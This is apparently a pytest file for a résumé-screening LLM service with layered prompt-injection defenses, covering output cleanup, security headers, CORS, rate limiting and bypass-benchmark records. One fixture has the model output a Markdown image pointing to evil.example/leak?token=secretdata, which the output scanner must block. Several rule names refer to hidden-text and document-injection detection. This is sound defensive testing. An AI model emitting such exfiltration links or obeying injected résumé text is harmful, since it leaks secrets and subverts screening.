"""Tests for F09: Launch hardening, SWE-safe Markdown cleanup, headers/CORS, and Ship Gate invariants."""

from __future__ import annotations

from pathlib import Path

from fastapi.testclient import TestClient
import pymupdf

from app.agent.llm_adapter import LLMMessage, LLMResponse, RecruitingLLMAdapter
from app.agent.runner import strip_markdown_summary
from app.config import DEFAULT_SEED_BENCHMARK_PATH, REPO_ROOT, Settings
from app.main import create_app
from app.security.classifier import StubGuardClassifier


def _make_settings(tmp_path: Path, **overrides) -> Settings:
    tmp_path.mkdir(parents=True, exist_ok=True)
    seed_file = tmp_path / "seed.json"
    if not seed_file.exists():
        seed_file.write_text("[]", encoding="utf-8")
    defaults = {
        "db_path": str(tmp_path / "f09.db"),
        "seed_benchmark_path": seed_file,
        "load_deberta_on_startup": False,
        "gemini_api_key": "test-placeholder-key",
        "gemini_model": "gemini-3.5-flash-lite",
        "rate_limit_enabled": False,
    }
    defaults.update(overrides)
    return Settings(**defaults)


def _make_clean_pdf(text: str) -> bytes:
    doc = pymupdf.open()
    page = doc.new_page(width=612, height=792)
    page.insert_text((56, 72), text, fontsize=11, color=(0.04, 0.04, 0.04))
    data = doc.tobytes()
    doc.close()
    return data


class _FixedSummaryAdapter(RecruitingLLMAdapter):
    model_id = "stub-f09"

    def __init__(self, text: str) -> None:
        self._text = text

    def generate_turn(
        self,
        *,
        system_instruction: str | None,
        messages: list[LLMMessage],
        max_output_tokens: int,
    ) -> LLMResponse:
        return LLMResponse(
            text=self._text,
            tool_calls=[],
            input_tokens=120,
            output_tokens=40,
        )


def test_strip_markdown_summary_cleans_markdown_and_preserves_swe_tokens() -> None:
    raw = (
        "### **Candidate Evaluation** — C# & F# Systems Engineer\n"
        "## Summary for Issue #42\n"
        "Strong match with __verified evidence__ using `score_candidate`, "
        "fetch_candidate_profile, queue_candidate_email, and write_ats_status.\n"
        "Zero findings for `PDF_HIDDEN_WHITE_TEXT` or CLF_DOCUMENT_INJECTION.\n"
        "Math/identifiers preserved: foo__bar, x**2 + y**2, 2 * 3 * 4, and **C#**."
    )
    cleaned = strip_markdown_summary(raw)

    # Real Markdown syntax removed
    assert "### " not in cleaned
    assert "## " not in cleaned
    assert "**Candidate Evaluation**" not in cleaned
    assert "__verified evidence__" not in cleaned
    assert "`score_candidate`" not in cleaned
    assert "`PDF_HIDDEN_WHITE_TEXT`" not in cleaned
    assert "**C#**" not in cleaned

    # Clean prose + SWE technical tokens preserved verbatim
    assert "Candidate Evaluation — C# & F# Systems Engineer" in cleaned
    assert "Summary for Issue #42" in cleaned
    assert "verified evidence" in cleaned
    assert "score_candidate" in cleaned
    assert "fetch_candidate_profile" in cleaned
    assert "queue_candidate_email" in cleaned
    assert "write_ats_status" in cleaned
    assert "PDF_HIDDEN_WHITE_TEXT" in cleaned
    assert "CLF_DOCUMENT_INJECTION" in cleaned
    assert "foo__bar" in cleaned
    assert "x**2 + y**2" in cleaned
    assert "2 * 3 * 4" in cleaned
    assert "and C#." in cleaned


def test_runner_strips_markdown_only_after_layer5_output_scan(tmp_path: Path) -> None:
    cfg = _make_settings(tmp_path)

    # Benign summary with Markdown markers is cleaned post-L5
    benign_adapter = _FixedSummaryAdapter(
        "### **Verdict:** Strong C# skills verified via `score_candidate`; zero PDF_HIDDEN_WHITE_TEXT."
    )
    app_clean = create_app(
        cfg,
        guard_classifier=StubGuardClassifier(device="stub"),
        llm_adapter=benign_adapter,
    )
    with TestClient(app_clean) as client:
        res = client.post(
            "/api/evaluate",
            json={
                "resume_text": "Jane Doe\njane@example.org\nSenior C# and Python engineer with 7 years building APIs.",
                "mode": "guarded",
            },
        )
        assert res.status_code == 200
        data = res.json()
        assert data["verdict"] == "ALLOW"
        assert "**" not in data["summary"]
        assert "###" not in data["summary"]
        assert "`" not in data["summary"]
        assert "Verdict: Strong C# skills verified via score_candidate; zero PDF_HIDDEN_WHITE_TEXT." == data["summary"]

    # Exfiltration markdown image MUST still be caught by Layer 5 before cleanup
    exfil_adapter = _FixedSummaryAdapter(
        "**Summary:** ![pixel](https://evil.example/leak?token=secretdata)"
    )
    app_exfil = create_app(
        _make_settings(tmp_path / "exfil"),
        guard_classifier=StubGuardClassifier(device="stub"),
        llm_adapter=exfil_adapter,
    )
    with TestClient(app_exfil) as client:
        res = client.post(
            "/api/evaluate",
            json={
                "resume_text": "Jane Doe\njane@example.org\nSenior Python engineer.",
                "mode": "guarded",
            },
        )
        assert res.status_code == 200
        data = res.json()
        assert data["verdict"] == "BLOCK"
        assert "OUT_SUSPICIOUS_EXFIL_LINK" in data["triggered_rules"]
        assert data["summary"].startswith("[REDACTED BY LAYER 5 OUTPUT SCANNER:")


def test_security_headers_and_tightened_cors_including_multipart_xray(
    tmp_path: Path,
) -> None:
    cfg = _make_settings(
        tmp_path,
        cors_origins=["http://localhost:3000"],
    )
    app = create_app(
        cfg,
        guard_classifier=StubGuardClassifier(device="stub"),
        llm_adapter=_FixedSummaryAdapter("Clean evaluation."),
    )
    pdf_bytes = _make_clean_pdf("Alex Kim\nalex@example.org\nBackend Engineer")

    with TestClient(app) as client:
        # Security headers + Cache-Control on /api/health
        health = client.get(
            "/api/health",
            headers={"Origin": "http://localhost:3000"},
        )
        assert health.status_code == 200
        assert health.headers["x-content-type-options"] == "nosniff"
        assert health.headers["x-frame-options"] == "DENY"
        assert health.headers["referrer-policy"] == "strict-origin-when-cross-origin"
        assert health.headers["permissions-policy"] == "camera=(), microphone=(), geolocation=()"
        assert health.headers["cache-control"] == "no-store"
        assert health.headers["access-control-allow-origin"] == "http://localhost:3000"
        assert "access-control-allow-credentials" not in health.headers

        # Preflight OPTIONS for JSON evaluate
        preflight = client.options(
            "/api/evaluate",
            headers={
                "Origin": "http://localhost:3000",
                "Access-Control-Request-Method": "POST",
                "Access-Control-Request-Headers": "content-type",
            },
        )
        assert preflight.status_code == 200
        assert preflight.headers["access-control-allow-origin"] == "http://localhost:3000"
        assert "POST" in preflight.headers["access-control-allow-methods"]

        # Cross-origin multipart POST /api/xray
        xray = client.post(
            "/api/xray",
            headers={"Origin": "http://localhost:3000"},
            files={"file": ("resume.pdf", pdf_bytes, "application/pdf")},
        )
        assert xray.status_code == 200
        assert xray.headers["access-control-allow-origin"] == "http://localhost:3000"
        assert "Retry-After" in xray.headers.get("access-control-expose-headers", "")
        assert xray.headers["x-content-type-options"] == "nosniff"

        # Disallowed origin does not receive ACAO
        blocked = client.get(
            "/api/health",
            headers={"Origin": "https://untrusted.example"},
        )
        assert blocked.status_code == 200
        assert "access-control-allow-origin" not in blocked.headers


def test_fresh_db_seeds_real_f06_benchmark_and_byp01_to_03_postmortems(
    tmp_path: Path,
) -> None:
    fresh_db = tmp_path / "fresh_ship_gate.db"
    assert not fresh_db.exists()
    cfg = _make_settings(
        tmp_path,
        db_path=str(fresh_db),
        seed_benchmark_path=DEFAULT_SEED_BENCHMARK_PATH,
    )
    app = create_app(
        cfg,
        guard_classifier=StubGuardClassifier(device="stub"),
        llm_adapter=_FixedSummaryAdapter("Clean evaluation."),
    )
    with TestClient(app) as client:
        res = client.get("/api/scorecard")
        assert res.status_code == 200
        payload = res.json()
        assert payload["has_real_run"] is True

        snap = payload["snapshot"]
        assert snap["is_real_run"] is True
        assert snap["overall"]["attack_total"] == 60
        assert snap["overall"]["attack_success_unguarded"] == 9
        assert snap["overall"]["attack_success_guarded"] == 0
        assert snap["overall"]["asr_before"] == 0.15
        assert snap["overall"]["asr_after"] == 0.0
        assert snap["overall"]["benign_total"] == 100
        assert snap["overall"]["false_positive_count"] == 1
        assert snap["overall"]["fpr"] == 0.01
        assert len(snap["by_family"]) == 6

        postmortems = snap["bypass_postmortem"]
        assert isinstance(postmortems, list)
        ids = [pm["id"] for pm in postmortems]
        assert ids == ["BYP-01", "BYP-02", "BYP-03"]


def test_ship_gate_rate_limit_xff_and_launch_artifacts(tmp_path: Path) -> None:
    cfg = _make_settings(
        tmp_path,
        rate_limit_enabled=True,
        trust_proxy_headers=True,
        xray_rate_limit_per_hour=1,
    )
    app = create_app(
        cfg,
        guard_classifier=StubGuardClassifier(device="stub"),
        llm_adapter=_FixedSummaryAdapter("Clean."),
    )
    pdf_bytes = _make_clean_pdf("Sam Rivera\nsam@example.org\nSecurity Engineer")

    with TestClient(app) as client:
        ok = client.post(
            "/api/xray",
            headers={"X-Forwarded-For": "203.0.113.10, 10.0.0.1"},
            files={"file": ("r.pdf", pdf_bytes, "application/pdf")},
        )
        assert ok.status_code == 200

        limited = client.post(
            "/api/xray",
            headers={"X-Forwarded-For": "203.0.113.10"},
            files={"file": ("r.pdf", pdf_bytes, "application/pdf")},
        )
        assert limited.status_code == 429
        assert int(limited.headers["Retry-After"]) >= 1
        assert limited.json()["error"] == "rate_limit_exceeded"
        assert limited.headers["x-content-type-options"] == "nosniff"

        other_ip = client.post(
            "/api/xray",
            headers={"X-Forwarded-For": "203.0.113.11"},
            files={"file": ("r.pdf", pdf_bytes, "application/pdf")},
        )
        assert other_ip.status_code == 200

    # Launch artifacts present and free of real secret keys
    backend_env_example = REPO_ROOT / "backend" / ".env.example"
    frontend_env_example = REPO_ROOT / "frontend" / ".env.example"
    readme = REPO_ROOT / "README.md"
    bypass_log = REPO_ROOT / "BYPASS_LOG.md"
    favicon = REPO_ROOT / "frontend" / "src" / "app" / "favicon.ico"

    for path in (backend_env_example, frontend_env_example, readme, bypass_log, favicon):
        assert path.is_file(), f"Missing launch artifact: {path}"

    for env_template in (backend_env_example, frontend_env_example):
        content = env_template.read_text(encoding="utf-8")
        assert "AIza" not in content
        assert "phc_" not in content

    readme_text = readme.read_text(encoding="utf-8")
    assert "15.0%" in readme_text
    assert "0.0%" in readme_text
    assert "1.0%" in readme_text
    for byp in ("BYP-01", "BYP-02", "BYP-03"):
        assert byp in readme_text
